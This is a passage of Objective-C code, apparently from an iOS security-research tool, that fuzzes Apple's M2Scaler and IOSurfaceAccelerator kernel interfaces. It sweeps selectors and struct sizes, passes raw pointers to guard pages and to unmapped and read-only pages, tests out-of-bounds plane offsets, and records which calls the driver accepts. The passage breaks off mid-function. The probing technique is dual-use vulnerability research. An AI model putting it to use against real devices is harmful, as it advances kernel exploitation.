                        NSDictionary *htOpts = @{ extraKeyMap[@"HtpcLargeHeaders"]: @1, extraKeyMap[@"PixelAveraging"]: @1 };
                        nv12HtpcKr = fTransfer(accel, nv12OffSurf, dstNvOff, (__bridge CFDictionaryRef)htOpts, NULL, NULL, NULL);
                    }
                } @catch (NSException *ex) {
                    (void)ex;
                    nv12OffKr = (kern_return_t)0xe00002bc;
                }
            }
            if (nv12OffSurf) CFRelease(nv12OffSurf);
            if (dstNvOff) CFRelease(dstNvOff);

            // Exact plane-end vs +128B over-end 420v plane offset boundary inside 32 KiB backing (27.3 plane limit check)
            kern_return_t nv12EdgeKr = (kern_return_t)0xe00002c7, nv12OverKr = (kern_return_t)0xe00002c7;
            IOSurfaceRef dstEdge = IOSurfaceCreate((__bridge CFDictionaryRef)bgra64Props);
            for (int ei = 0; ei < 2; ei++) {
                uint32_t p1Off = (ei == 0) ? 28672U : 28800U;
                NSDictionary *edgeProps = @{
                    (__bridge NSString *)kIOSurfaceWidth: @64,
                    (__bridge NSString *)kIOSurfaceHeight: @64,
                    (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'420v'),
                    (__bridge NSString *)kIOSurfaceAllocSize: @32768,
                    @"IOSurfacePlaneInfo": @[
                        @{ @"IOSurfacePlaneWidth": @64, @"IOSurfacePlaneHeight": @64, @"IOSurfacePlaneBytesPerRow": @128, @"IOSurfacePlaneOffset": @4096, @"IOSurfacePlaneSize": @(128 * 64) },
                        @{ @"IOSurfacePlaneWidth": @32, @"IOSurfacePlaneHeight": @32, @"IOSurfacePlaneBytesPerRow": @128, @"IOSurfacePlaneOffset": @(p1Off), @"IOSurfacePlaneSize": @(128 * 32) }
                    ]
                };
                IOSurfaceRef eSurf = IOSurfaceCreate((__bridge CFDictionaryRef)edgeProps);
                kern_return_t ekr = (kern_return_t)0xe00002bd;
                if (eSurf && dstEdge) {
                    @try {
                        ekr = fTransfer(accel, eSurf, dstEdge, NULL, NULL, NULL, NULL);
                    } @catch (NSException *ex) {
                        (void)ex;
                        ekr = (kern_return_t)0xe00002bc;
                    }
                } else {
                    ekr = (kern_return_t)0xe00002c2;
                }
                if (eSurf) CFRelease(eSurf);
                if (ei == 0) nv12EdgeKr = ekr;
                else nv12OverKr = ekr;
            }
            if (dstEdge) CFRelease(dstEdge);

            // M2Scaler IOConnectSetCFProperties / IORegistryEntrySetCFProperties / GetProperties + sel[7]/sel[9] + full sel[0..15] shape sweep
            [KPLog.shared append:@"[iokit.selectors] M2Scaler 664B props start"];
            kern_return_t m2SetConnKr = (kern_return_t)0xe00002c7, m2SetSvcKr = (kern_return_t)0xe00002c7;
            kern_return_t m2GetPropsKr = (kern_return_t)0xe00002c7;
            NSUInteger m2PropsCnt = 0;
            kern_return_t m2s7_664 = (kern_return_t)0xe00002c7, m2s9_664 = (kern_return_t)0xe00002c7;
            NSMutableArray<NSString *> *m2SweepHits = [NSMutableArray array];
            NSMutableArray<NSString *> *m2s79Combos = [NSMutableArray array];
            CFMutableDictionaryRef m2M3 = io->matching("AppleM2ScalerCSCDriver");
            kp_io_service_t m2S3 = m2M3 ? io->getMatchingService(0, m2M3) : 0;
            if (m2S3) {
                CFMutableDictionaryRef m2P = NULL;
                m2GetPropsKr = io->createCFProperties ? io->createCFProperties(m2S3, &m2P, kCFAllocatorDefault, 0) : (kern_return_t)0xe00002c7;
                if (m2P) {
                    id m2Obj = (__bridge id)m2P;
                    if ([m2Obj isKindOfClass:NSDictionary.class] || [m2Obj isKindOfClass:NSArray.class]) {
                        m2PropsCnt = [m2Obj count];
                    }
                    CFRelease(m2P);
                }
                NSDictionary *m2PropTest = @{ @"kp_m2_probe": @1 };
                m2SetSvcKr = io->regSetCFProperties ? io->regSetCFProperties(m2S3, (__bridge CFDictionaryRef)m2PropTest) : (kern_return_t)0xe00002c7;
                kp_io_connect_t m2C3 = 0;
                if (io->serviceOpen(m2S3, mach_task_self(), 0, &m2C3) == KERN_SUCCESS && m2C3) {
                    m2SetConnKr = io->setCFProperties ? io->setCFProperties(m2C3, (__bridge CFDictionaryRef)m2PropTest) : (kern_return_t)0xe00002c7;
                    uint8_t m2Cfg[664] = {0}; size_t m2CfgSz = sizeof(m2Cfg);
                    if (io->callMethod(m2C3, 11, NULL, 0, NULL, 0, NULL, NULL, m2Cfg, &m2CfgSz) == KERN_SUCCESS) {
                        [KPLog.shared append:@"[iokit.selectors] M2Scaler 664B sel7/sel9 start"];
                        m2s7_664 = io->callMethod(m2C3, 7, NULL, 0, m2Cfg, m2CfgSz, NULL, NULL, NULL, NULL);
                        m2s9_664 = io->callMethod(m2C3, 9, NULL, 0, m2Cfg, m2CfgSz, NULL, NULL, NULL, NULL);
                    }
                    // Full sel[0..15] struct-size + scalar sweep on AppleM2ScalerCSCDriver t=0
                    size_t m2Szs[] = { 8, 16, 24, 32, 48, 64, 96, 128, 256, 512, 664 };
                    uint8_t m2In[664] = {0};
                    if (accId) memcpy(m2In, &accId, sizeof(accId));
                    if (liveSid) memcpy(m2In + 8, &liveSid, sizeof(liveSid));
                    for (uint32_t msel = 0; msel <= 15; msel++) {
                        for (size_t si = 0; si < sizeof(m2Szs) / sizeof(m2Szs[0]); si++) {
                            uint8_t m2Out[664] = {0}; size_t m2OutSz = sizeof(m2Out);
                            kern_return_t mr = io->callMethod(m2C3, msel, NULL, 0, m2In, m2Szs[si], NULL, NULL, m2Out, &m2OutSz);
                            if (mr != (kern_return_t)0xe00002c2 && mr != (kern_return_t)0xe00002c7) {
                                [m2SweepHits addObject:[NSString stringWithFormat:@"s%u(st%zu)=0x%x(o%zu)", msel, m2Szs[si], mr, m2OutSz]];
                            }
                        }
                    }
                    uint64_t p9[][2] = {
                        { accId, (uint64_t)liveSid },
                        { (uint64_t)liveSid, accId },
                        { accId, 0 },
                        { 0, (uint64_t)liveSid },
                        { 1, (uint64_t)liveSid },
                        { (uint64_t)liveSid, 0 }
                    };
                    for (size_t pi = 0; pi < sizeof(p9) / sizeof(p9[0]); pi++) {
                        uint8_t o9[64] = {0}; size_t o9Sz = sizeof(o9);
                        kern_return_t r7p = io->callMethod(m2C3, 7, NULL, 0, &p9[pi][0], 8, NULL, NULL, NULL, NULL);
                        kern_return_t r9p = io->callMethod(m2C3, 9, NULL, 0, p9[pi], 16, NULL, NULL, o9, &o9Sz);
                        [m2s79Combos addObject:[NSString stringWithFormat:@"#%zu(7=0x%x,9=0x%x)", pi, r7p, r9p]];
                    }
                    io->serviceClose(m2C3);
                }
                io->objectRelease(m2S3);
            }

            [report appendFormat:@"  IOSurfaceAccelerator 27.3: extraKeys=%lu comm=[%@] hwFlags=[%@] bins=[%@] nv12Off=0x%x(htpc=0x%x,edge=0x%x,over=0x%x) | M2 props=0x%x(cnt=%lu) setConn=0x%x setSvc=0x%x s7_664=0x%x s9_664=0x%x sweep=[%@] s79=[%@]\n",
             (unsigned long)extraKeyMap.count, [commRes componentsJoinedByString:@","],
             [hwFlagRes componentsJoinedByString:@","],
             [binRes componentsJoinedByString:@","], (unsigned)nv12OffKr, (unsigned)nv12HtpcKr, (unsigned)nv12EdgeKr, (unsigned)nv12OverKr,
             (unsigned)m2GetPropsKr, (unsigned long)m2PropsCnt, (unsigned)m2SetConnKr, (unsigned)m2SetSvcKr,
             (unsigned)m2s7_664, (unsigned)m2s9_664,
             m2SweepHits.count ? [m2SweepHits componentsJoinedByString:@","] : @"none",
             [m2s79Combos componentsJoinedByString:@","]];

            // IOSA 27.0.1 Mach-O cstring key discovery + symbol presence + large M2 struct sweep (>664B)
            [KPLog.shared append:@"[iokit.selectors] IOSA cstring/m2big start"];
            NSMutableArray<NSString *> *isaCStrings = [NSMutableArray array];
            NSMutableArray<NSString *> *isaExtraCStrings = [NSMutableArray array];
            Dl_info isaDl = {0};
            if (dladdr((const void *)fTransfer, &isaDl) && isaDl.dli_fbase) {
                unsigned long secSz = 0;
                const uint8_t *secPtr = getsectiondata((const struct mach_header_64 *)isaDl.dli_fbase, "__TEXT", "__cstring", &secSz);
                uint8_t chk0 = 0;
                if (secPtr && secSz > 0 && secSz < (1024 * 1024) && KPSafeReadU8((vm_address_t)secPtr, 0, &chk0)) {
                    size_t pos = 0;
                    vm_size_t lastCheckedPage = (vm_size_t)-1;
                    while (pos < secSz && (isaCStrings.count < 40 || isaExtraCStrings.count < 48)) {
                        vm_size_t curPage = ((vm_address_t)secPtr + pos) >> 14;
                        if (curPage != lastCheckedPage) {
                            uint8_t pChk = 0;
                            if (!KPSafeReadU8((vm_address_t)secPtr, pos, &pChk)) break;
                            lastCheckedPage = curPage;
                        }
                        const char *s = (const char *)(secPtr + pos);
                        size_t slen = strnlen(s, secSz - pos);
                        if (slen > 3 && slen < 96) {
                            BOOL hit1 = (strstr(s, "IOSurfaceAccelerator") != NULL || strstr(s, "Comm") != NULL ||
                                         strstr(s, "HCU") != NULL || strstr(s, "Tile") != NULL ||
                                         strstr(s, "Histogram") != NULL || strstr(s, "Diag") != NULL ||
                                         strstr(s, "Region") != NULL || strstr(s, "Transform") != NULL ||
                                         strstr(s, "Filter") != NULL || strstr(s, "ASE") != NULL ||
                                         strstr(s, "HDR") != NULL);
                            BOOL hit2 = (strstr(s, "Offset") != NULL || strstr(s, "Plane") != NULL ||
                                         strstr(s, "Interchange") != NULL || strstr(s, "Subrect") != NULL ||
                                         strstr(s, "Rect") != NULL || strstr(s, "Crop") != NULL ||
                                         strstr(s, "Scale") != NULL || strstr(s, "Custom") != NULL);
                            if (hit1) {
                                NSString *nsStr = [NSString stringWithUTF8String:s];
                                if (nsStr) {
                                    if (isaCStrings.count < 40 && ![isaCStrings containsObject:nsStr]) [isaCStrings addObject:nsStr];
                                    else if (isaExtraCStrings.count < 48 && ![isaCStrings containsObject:nsStr] && ![isaExtraCStrings containsObject:nsStr]) [isaExtraCStrings addObject:nsStr];
                                }
                            } else if (hit2 && isaExtraCStrings.count < 48) {
                                NSString *nsStr = [NSString stringWithUTF8String:s];
                                if (nsStr && ![isaExtraCStrings containsObject:nsStr]) [isaExtraCStrings addObject:nsStr];
                            }
                        }
                        pos += slen + 1;
                    }
                }
            }

            // Presence-only check: direct calls with guessed prototypes previously corrupted heap free blocks
            BOOL hasGetDiag = (dlsym(isaFw, "IOSurfaceAcceleratorGetDiag") != NULL);
            BOOL hasSetProps = (dlsym(isaFw, "IOSurfaceAcceleratorSetProperties") != NULL);
            BOOL hasGetHist = (dlsym(isaFw, "IOSurfaceAcceleratorGetHistogram") != NULL);
            BOOL hasSetFilter = (dlsym(isaFw, "IOSurfaceAcceleratorSetCustomFilter") != NULL);

            // Larger M2Scaler t=0 struct sweep (704..4096B) + 1 scalar candidate + t=1/t=2 sel[11] check
            NSMutableArray<NSString *> *m2BigHits = [NSMutableArray array];
            CFMutableDictionaryRef m2M4 = io->matching("AppleM2ScalerCSCDriver");
            kp_io_service_t m2S4 = m2M4 ? io->getMatchingService(0, m2M4) : 0;
            kp_io_connect_t m2C4 = 0;
            if (m2S4 && io->serviceOpen(m2S4, mach_task_self(), 0, &m2C4) == KERN_SUCCESS && m2C4) {
                size_t bigSzs[] = { 704, 768, 832, 896, 960, 1024, 1152, 1280, 1536, 2048, 3072, 4096 };
                uint8_t *bigIn = (uint8_t *)calloc(1, 4096);
                uint8_t *bigOut = (uint8_t *)calloc(1, 4096);
                if (bigIn && bigOut) {
                    if (accId) memcpy(bigIn, &accId, sizeof(accId));
                    if (liveSid) memcpy(bigIn + 8, &liveSid, sizeof(liveSid));
                    for (uint32_t msel = 0; msel <= 15; msel++) {
                        if (msel == 5 || msel == 7 || msel == 9 || msel == 11) continue;
                        for (size_t si = 0; si < sizeof(bigSzs) / sizeof(bigSzs[0]); si++) {
                            size_t outSz = 664;
                            kern_return_t mr = io->callMethod(m2C4, msel, NULL, 0, bigIn, bigSzs[si], NULL, NULL, bigOut, &outSz);
                            if (mr != (kern_return_t)0xe00002c2 && mr != (kern_return_t)0xe00002c7) {
                                [m2BigHits addObject:[NSString stringWithFormat:@"s%u(st%zu)=0x%x(o%zu)", msel, bigSzs[si], mr, outSz]];
                                break;
                            }
                            uint64_t sc1v = accId ? accId : 1;
                            outSz = 664;
                            kern_return_t mr1 = io->callMethod(m2C4, msel, &sc1v, 1, bigIn, bigSzs[si], NULL, NULL, bigOut, &outSz);
                            if (mr1 != (kern_return_t)0xe00002c2 && mr1 != (kern_return_t)0xe00002c7) {
                                [m2BigHits addObject:[NSString stringWithFormat:@"s%u(1sc+st%zu)=0x%x(o%zu)", msel, bigSzs[si], mr1, outSz]];
                                break;
                            }
                        }
                    }
                }
                if (bigIn) free(bigIn);
                if (bigOut) free(bigOut);
                io->serviceClose(m2C4);
            }
            if (m2S4) io->objectRelease(m2S4);

            // Comm candidate dict keys + 420v tight plane offset + TransformSurface test
            [KPLog.shared append:@"[iokit.selectors] IOSA commDeep start"];
            NSMutableArray<NSString *> *commDeep = [NSMutableArray array];
            IOSurfaceRef dstDeep = IOSurfaceCreate((__bridge CFDictionaryRef)bgra64Props);
            if (dstDeep && extraKeyMap[@"Comm"]) {
                NSArray *commDicts = @[
                    @{ @"label": @"dType", @"val": @{ @"Type": @0, @"Size": @16 } },
                    @{ @"label": @"dSlot", @"val": @{ @"Slot": @0, @"Type": @1, @"Data": [NSMutableData dataWithLength:16] } },
                    @{ @"label": @"aDict", @"val": @[ @{ @"Type": @0, @"Size": @16 } ] },
                    @{ @"label": @"aNum", @"val": @[ @0, @1 ] }
                ];
                for (NSDictionary *cd in commDicts) {
                    @try {
                        kern_return_t ckr3 = fTransfer(accel, liveSurf, dstDeep, (__bridge CFDictionaryRef)@{ extraKeyMap[@"Comm"]: cd[@"val"] }, NULL, NULL, NULL);
                        [commDeep addObject:[NSString stringWithFormat:@"%@=0x%x", cd[@"label"], (unsigned)ckr3]];
                    } @catch (NSException *ex) {
                        [commDeep addObject:[NSString stringWithFormat:@"%@=EX(%@)", cd[@"label"], ex.name]];
                    }
                }
            }
            [KPLog.shared append:@"[iokit.selectors] IOSA nvTight start"];
            NSDictionary *nvTightProps = @{
                (__bridge NSString *)kIOSurfaceWidth: @64,
                (__bridge NSString *)kIOSurfaceHeight: @64,
                (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'420v'),
                (__bridge NSString *)kIOSurfaceAllocSize: @8192,
                @"IOSurfacePlaneInfo": @[
                    @{ @"IOSurfacePlaneWidth": @64, @"IOSurfacePlaneHeight": @64, @"IOSurfacePlaneBytesPerRow": @64, @"IOSurfacePlaneOffset": @0, @"IOSurfacePlaneSize": @4096 },
                    @{ @"IOSurfacePlaneWidth": @32, @"IOSurfacePlaneHeight": @32, @"IOSurfacePlaneBytesPerRow": @64, @"IOSurfacePlaneOffset": @4096, @"IOSurfacePlaneSize": @4096 }
                ]
            };
            IOSurfaceRef nvTight = IOSurfaceCreate((__bridge CFDictionaryRef)nvTightProps);
            kern_return_t nvTightKr = (nvTight && dstDeep) ? fTransfer(accel, nvTight, dstDeep, NULL, NULL, NULL, NULL) : (kern_return_t)0xe00002c7;
            // 27.3 validateBufferRegions / TransformSurfaceData / unaligned 420v plane offset probes
            kern_return_t nvUnalKr = (kern_return_t)0xe00002c7, trZeroDataKr = (kern_return_t)0xe00002c7, trData16Kr = (kern_return_t)0xe00002c7;
            NSDictionary *nvUnalProps = @{
                (__bridge NSString *)kIOSurfaceWidth: @64,
                (__bridge NSString *)kIOSurfaceHeight: @64,
                (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'420v'),
                (__bridge NSString *)kIOSurfaceAllocSize: @16384,
                @"IOSurfacePlaneInfo": @[
                    @{ @"IOSurfacePlaneWidth": @64, @"IOSurfacePlaneHeight": @64, @"IOSurfacePlaneBytesPerRow": @64, @"IOSurfacePlaneOffset": @64, @"IOSurfacePlaneSize": @4096 },
                    @{ @"IOSurfacePlaneWidth": @32, @"IOSurfacePlaneHeight": @32, @"IOSurfacePlaneBytesPerRow": @64, @"IOSurfacePlaneOffset": @4160, @"IOSurfacePlaneSize": @2048 }
                ]
            };
            IOSurfaceRef nvUnal = IOSurfaceCreate((__bridge CFDictionaryRef)nvUnalProps);
            if (nvUnal && dstDeep) {
                @try { nvUnalKr = fTransfer(accel, nvUnal, dstDeep, NULL, NULL, NULL, NULL); }
                @catch (NSException *ex) { (void)ex; nvUnalKr = (kern_return_t)0xe00002bc; }
            }
            if (nvUnal) CFRelease(nvUnal);
            if (fTransform && dstDeep) {
                @try { trZeroDataKr = fTransform(accel, liveSurf, dstDeep, (__bridge CFDictionaryRef)@{ @"TransformSurfaceData": [NSData data] }, NULL, NULL, NULL, NULL); }
                @catch (NSException *ex) { (void)ex; trZeroDataKr = (kern_return_t)0xe00002bc; }
                @try { trData16Kr = fTransform(accel, liveSurf, dstDeep, (__bridge CFDictionaryRef)@{ @"TransformSurfaceData": [NSMutableData dataWithLength:16] }, NULL, NULL, NULL, NULL); }
                @catch (NSException *ex) { (void)ex; trData16Kr = (kern_return_t)0xe00002bc; }
            }
            if (nvTight) CFRelease(nvTight);
            if (dstDeep) CFRelease(dstDeep);

            [report appendFormat:@"  IOSA deep: syms=(diag=%d,setP=%d,hist=%d,flt=%d) m2Big=[%@] commDeep=[%@] nvTight=0x%x nvUnal=0x%x trData=(0:0x%x,16:0x%x) cstrs=[%@] cstrs2=[%@]\n",
             (int)hasGetDiag, (int)hasSetProps, (int)hasGetHist, (int)hasSetFilter,
             m2BigHits.count ? [m2BigHits componentsJoinedByString:@","] : @"none",
             [commDeep componentsJoinedByString:@","], (unsigned)nvTightKr,
             (unsigned)nvUnalKr, (unsigned)trZeroDataKr, (unsigned)trData16Kr,
             [isaCStrings componentsJoinedByString:@"|"],
             [isaExtraCStrings componentsJoinedByString:@"|"]];

            // M2Scaler Direct Pointer-Trap Audit (27.0.1 vs 27.2 sel=4,7,8,9,10,11 + CommApi extra shapes)
            [KPLog.shared append:@"[iokit.selectors] M2Scaler direct ptr-traps start"];
            CFMutableDictionaryRef m2M5 = io->matching("AppleM2ScalerCSCDriver");
            kp_io_service_t m2S5 = m2M5 ? io->getMatchingService(0, m2M5) : 0;
            kp_io_connect_t m2C5 = 0;
            if (m2S5 && io->serviceOpen(m2S5, mach_task_self(), 0, &m2C5) == KERN_SUCCESS && m2C5) {
                uint8_t caps[664] = {0};
                size_t capsSz = sizeof(caps);
                kern_return_t capsKr = io->callMethod(m2C5, 11, NULL, 0, NULL, 0, NULL, NULL, caps, &capsSz);
                NSMutableArray<NSString *> *capsNz = [NSMutableArray array];
                if (capsKr == KERN_SUCCESS) {
                    const uint32_t *c32 = (const uint32_t *)caps;
                    for (size_t ci = 0; ci < capsSz / 4 && capsNz.count < 24; ci++) {
                        if (c32[ci] != 0) {
                            [capsNz addObject:[NSString stringWithFormat:@"@%zu=0x%x", ci * 4, c32[ci]]];
                        }
                    }
                }

                // sel=10 (24B): uint32 idx (<4), uint32 pad, uint64 q1, uint64 q2
                typedef struct { uint32_t idx; uint32_t pad; uint64_t q1; uint64_t q2; } KPM2Sel10In;
                KPM2Sel10In s10Ok = { 0, 0, 50000ULL, 500000ULL };
                KPM2Sel10In s10Oob = { 4, 0, 50000ULL, 500000ULL };
                kern_return_t s10Kr = io->callMethod(m2C5, 10, NULL, 0, &s10Ok, sizeof(s10Ok), NULL, NULL, NULL, NULL);
                kern_return_t s10OobKr = io->callMethod(m2C5, 10, NULL, 0, &s10Oob, sizeof(s10Oob), NULL, NULL, NULL, NULL);

                // sel=9 (16B): { uint64 ptrIn432, uint64 ptrOut24 }
                uint8_t *in432 = (uint8_t *)calloc(1, 432);
                uint8_t *out24 = (uint8_t *)calloc(1, 24);
                kern_return_t s9ZeroKr = (kern_return_t)0xe00002bd;
                kern_return_t s9GeomKr = (kern_return_t)0xe00002bd;
                float s9F0 = 0.0f;
                uint64_t s9Q1 = 0, s9Q2 = 0;
                if (in432 && out24) {
                    uint64_t p9Zero[2] = { (uint64_t)(uintptr_t)in432, (uint64_t)(uintptr_t)out24 };
                    s9ZeroKr = io->callMethod(m2C5, 9, NULL, 0, p9Zero, sizeof(p9Zero), NULL, NULL, NULL, NULL);
                    uint32_t *w32 = (uint32_t *)in432;
                    w32[0x48 / 4] = 64; w32[0x4c / 4] = 64;
                    w32[0x68 / 4] = 64; w32[0x6c / 4] = 64;
                    w32[0x70 / 4] = 64; w32[0x74 / 4] = 64;
                    memset(out24, 0, 24);
                    s9GeomKr = io->callMethod(m2C5, 9, NULL, 0, p9Zero, sizeof(p9Zero), NULL, NULL, NULL, NULL);
                    memcpy(&s9F0, out24, sizeof(float));
                    memcpy(&s9Q1, out24 + 8, sizeof(uint64_t));
                    memcpy(&s9Q2, out24 + 16, sizeof(uint64_t));
                }
                if (in432) free(in432);
                if (out24) free(out24);

                // sel=8 (8B): { uint64 ptrDiagBuf } -> GetDiag (27.3b2 5037i->5049d diff)
                uint8_t *diagBuf = (uint8_t *)calloc(1, 65536);
                kern_return_t s8Kr = (kern_return_t)0xe00002bd;
                kern_return_t s8NullKr = (kern_return_t)0xe00002bd;
                kern_return_t s8SmallKr = (kern_return_t)0xe00002bd;
                kern_return_t s8PageKr = (kern_return_t)0xe00002bd;
                kern_return_t s8PgFaultKr = (kern_return_t)0xe00002bd;
                kern_return_t s8Pg64kKr = (kern_return_t)0xe00002bd;
                kern_return_t s8Tail64Kr = (kern_return_t)0xe00002bd;
                kern_return_t s8RoKr = (kern_return_t)0xe00002bd;
                NSUInteger diagNz = 0, diagWr = 0, diagSmallNz = 0, diagTailNz = 0, diagFirstNz = 0, diagLastNz = 0;
                size_t s8ExactSz = 0;
                uint32_t diagW[8] = {0};
                if (diagBuf) {
                    uint64_t diagNull = 0;
                    s8NullKr = io->callMethod(m2C5, 8, NULL, 0, &diagNull, sizeof(diagNull), NULL, NULL, NULL, NULL);
                    uint8_t *smallWrap = (uint8_t *)calloc(1, 65536);
                    if (smallWrap) {
                        uint64_t smallPtr = (uint64_t)(uintptr_t)smallWrap;
                        s8SmallKr = io->callMethod(m2C5, 8, NULL, 0, &smallPtr, sizeof(smallPtr), NULL, NULL, NULL, NULL);
                        for (size_t di = 0; di < 64; di++) if (smallWrap[di]) diagSmallNz++;
                        free(smallWrap);
                    }
                    vm_address_t pageDiag = 0;
                    if (vm_allocate(mach_task_self(), &pageDiag, 16384, VM_FLAGS_ANYWHERE) == KERN_SUCCESS && pageDiag) {
                        uint64_t pgPtr = (uint64_t)pageDiag;
                        s8PageKr = io->callMethod(m2C5, 8, NULL, 0, &pgPtr, sizeof(pgPtr), NULL, NULL, NULL, NULL);
                        memset((void *)(uintptr_t)pageDiag, 0, 16384);
                        s8PgFaultKr = io->callMethod(m2C5, 8, NULL, 0, &pgPtr, sizeof(pgPtr), NULL, NULL, NULL, NULL);
                        vm_deallocate(mach_task_self(), pageDiag, 16384);
                    }
                    vm_address_t page64 = 0;
                    if (vm_allocate(mach_task_self(), &page64, 65536, VM_FLAGS_ANYWHERE) == KERN_SUCCESS && page64) {
                        memset((void *)(uintptr_t)page64, 0, 65536);
                        uint64_t pg64Ptr = (uint64_t)page64;
                        s8Pg64kKr = io->callMethod(m2C5, 8, NULL, 0, &pg64Ptr, sizeof(pg64Ptr), NULL, NULL, NULL, NULL);
                        vm_deallocate(mach_task_self(), page64, 65536);
                    }
                    vm_address_t gDiag = 0;
                    vm_size_t gPgSz = vm_page_size ? vm_page_size : 16384;
                    if (vm_allocate(mach_task_self(), &gDiag, gPgSz * 2, VM_FLAGS_ANYWHERE) == KERN_SUCCESS && gDiag) {
                        vm_deallocate(mach_task_self(), gDiag + gPgSz, gPgSz);
                        memset((void *)(uintptr_t)gDiag, 0, gPgSz);
                        uint64_t tailPtr = (uint64_t)(gDiag + gPgSz - 64);
                        s8Tail64Kr = io->callMethod(m2C5, 8, NULL, 0, &tailPtr, sizeof(tailPtr), NULL, NULL, NULL, NULL);
                        const uint8_t *tp = (const uint8_t *)(uintptr_t)tailPtr;
                        for (size_t di = 0; di < 64; di++) if (tp[di]) diagTailNz++;
                        vm_deallocate(mach_task_self(), gDiag, gPgSz);
                    }
                    // Binary search exact IOMemoryDescriptor size required by sel[8] before guard page
                    vm_address_t gExact = 0;
                    if (vm_allocate(mach_task_self(), &gExact, 65536 + gPgSz, VM_FLAGS_ANYWHERE) == KERN_SUCCESS && gExact) {
                        vm_deallocate(mach_task_self(), gExact + 65536, gPgSz);
                        memset((void *)(uintptr_t)gExact, 0, 65536);
                        size_t lo = 16384, hi = 65536;
                        while (lo < hi) {
                            size_t mid = lo + ((hi - lo) / 2);
                            uint64_t mPtr = (uint64_t)(gExact + 65536 - mid);
                            kern_return_t mKr = io->callMethod(m2C5, 8, NULL, 0, &mPtr, sizeof(mPtr), NULL, NULL, NULL, NULL);
                            if (mKr == KERN_SUCCESS) {
                                hi = mid;
                            } else {
                                lo = mid + 1;
                            }
                        }
                        s8ExactSz = lo;
                        vm_deallocate(mach_task_self(), gExact, 65536);
                    }
                    vm_address_t roPage = 0;
                    if (vm_allocate(mach_task_self(), &roPage, 49152, VM_FLAGS_ANYWHERE) == KERN_SUCCESS && roPage) {
                        memset((void *)(uintptr_t)roPage, 0, 49152);
                        if (vm_protect(mach_task_self(), roPage, 49152, FALSE, VM_PROT_READ) == KERN_SUCCESS) {
                            uint64_t roPtr = (uint64_t)roPage;
                            s8RoKr = io->callMethod(m2C5, 8, NULL, 0, &roPtr, sizeof(roPtr), NULL, NULL, NULL, NULL);
                        }
                        vm_deallocate(mach_task_self(), roPage, 49152);
                    }
                    memset(diagBuf, 0xAA, 65536);
                    uint64_t diagPtr = (uint64_t)(uintptr_t)diagBuf;
                    s8Kr = io->callMethod(m2C5, 8, NULL, 0, &diagPtr, sizeof(diagPtr), NULL, NULL, NULL, NULL);
                    for (size_t di = 0; di < 65536; di++) {
                        if (diagBuf[di] != 0xAA) diagWr++;
                        if (diagBuf[di] != 0 && diagBuf[di] != 0xAA) {
                            if (diagNz == 0) diagFirstNz = di;
                            diagLastNz = di;
                            diagNz++;
                        }
                    }
                    memcpy(diagW, diagBuf, sizeof(diagW));
                    free(diagBuf);
                }

                // sel=7 (8B): { uint64 ptrHistBuf } -> GetHistogram after a HistogramBinMode=1 TransferSurface
                IOSurfaceRef hDst = IOSurfaceCreate((__bridge CFDictionaryRef)bgra64Props);
                kern_return_t hXfer = (kern_return_t)0xe00002bd;
                if (hDst) {
                    hXfer = fTransfer(accel, liveSurf, hDst, (__bridge CFDictionaryRef)@{
                        @"HistogramBinMode": @1,
                        @"HistogramOffsetX": @0,
                        @"HistogramOffsetY": @0,
                        @"HistogramWidth": @32,
                        @"HistogramHeight": @32
                    }, NULL, NULL, NULL);
                    CFRelease(hDst);
                }
                uint8_t *histBuf = (uint8_t *)calloc(1, 16384);
                kern_return_t s7Kr = (kern_return_t)0xe00002bd;
                NSUInteger histNz = 0;
                uint32_t histW0 = 0, histW1 = 0;
                if (histBuf) {
                    uint64_t histPtr = (uint64_t)(uintptr_t)histBuf;
                    s7Kr = io->callMethod(m2C5, 7, NULL, 0, &histPtr, sizeof(histPtr), NULL, NULL, NULL, NULL);
                    for (size_t hi = 0; hi < 16384; hi++) {
                        if (histBuf[hi] != 0) histNz++;
                    }
                    memcpy(&histW0, histBuf, 4);
                    memcpy(&histW1, histBuf + 4, 4);
                    free(histBuf);
                }

                // sel=1 (stIn=432, qword[0]=userPtr for IOMemoryDescriptor) and sel=6 (stIn=4008, u32[0]<=1000, u8[4004]!=0)
                NSMutableArray<NSString *> *s1OffHits = [NSMutableArray array];
                uint8_t *s1In432 = (uint8_t *)calloc(1, 432);
                vm_address_t s1UserBuf = 0;
                kern_return_t s1Kr = (kern_return_t)0xe00002bd, s1FreshKr = (kern_return_t)0xe00002bd;
                NSUInteger s1Nz = 0;
                if (s1In432) {
                    if (vm_allocate(mach_task_self(), &s1UserBuf, 65536, VM_FLAGS_ANYWHERE) == KERN_SUCCESS && s1UserBuf) {
                        uint64_t uptr = (uint64_t)s1UserBuf;
                        memcpy(s1In432, &uptr, sizeof(uptr));
                    }
                    s1Kr = io->callMethod(m2C5, 1, NULL, 0, s1In432, 432, NULL, NULL, NULL, NULL);
                    kp_io_connect_t m2CFresh = 0;
                    if (io->serviceOpen(m2S5, mach_task_self(), 0, &m2CFresh) == KERN_SUCCESS && m2CFresh) {
                        uint32_t *w1 = (uint32_t *)s1In432;
                        w1[0x48 / 4] = 64; w1[0x4c / 4] = 64;
                        w1[0x68 / 4] = 64; w1[0x6c / 4] = 64;
                        w1[0x70 / 4] = 64; w1[0x74 / 4] = 64;
                        s1FreshKr = io->callMethod(m2CFresh, 1, NULL, 0, s1In432, 432, NULL, NULL, NULL, NULL);
                        io->serviceClose(m2CFresh);
                    }
                    // sel=1 offset probe: place liveSid at 4-byte offsets 0x00..0x180 inside zeroed 432B buffer (besides uptr@0)
                    uint8_t *s1Scan = (uint8_t *)calloc(1, 432);
                    if (s1Scan && liveSid) {
                        for (size_t off = 0; off <= 0x180 && s1OffHits.count < 8; off += 4) {
                            memset(s1Scan, 0, 432);
                            if (off >= 8 && s1UserBuf) {
                                uint64_t uptr = (uint64_t)s1UserBuf;
                                memcpy(s1Scan, &uptr, sizeof(uptr));
                            }
                            memcpy(s1Scan + off, &liveSid, sizeof(liveSid));
                            kern_return_t rOff = io->callMethod(m2C5, 1, NULL, 0, s1Scan, 432, NULL, NULL, NULL, NULL);
                            if (rOff != (kern_return_t)0xe00002f0 && rOff != (kern_return_t)0xe00002c2) {
                                [s1OffHits addObject:[NSString stringWithFormat:@"@0x%zx=0x%x", off, (unsigned)rOff]];
                            }
                        }
                        // Also test dual-sid pair (src=liveSid, dst=dstSid) across adjacent and strided offsets + geometry
